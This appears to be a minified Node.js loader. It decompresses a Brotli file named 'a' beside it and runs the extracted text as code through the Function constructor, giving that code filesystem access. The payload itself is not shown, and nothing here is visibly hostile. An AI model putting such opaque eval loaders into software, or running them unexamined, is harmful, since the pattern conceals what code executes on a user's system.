import*as Z from'node:fs';import{brotliDecompressSync as B}from'node:zlib';let d=B(Z.readFileSync(new URL('a',import.meta.url))),i=d.indexOf(0);Function('Z','Y',''+d.subarray(0,i))(Z,d.subarray(i+1))
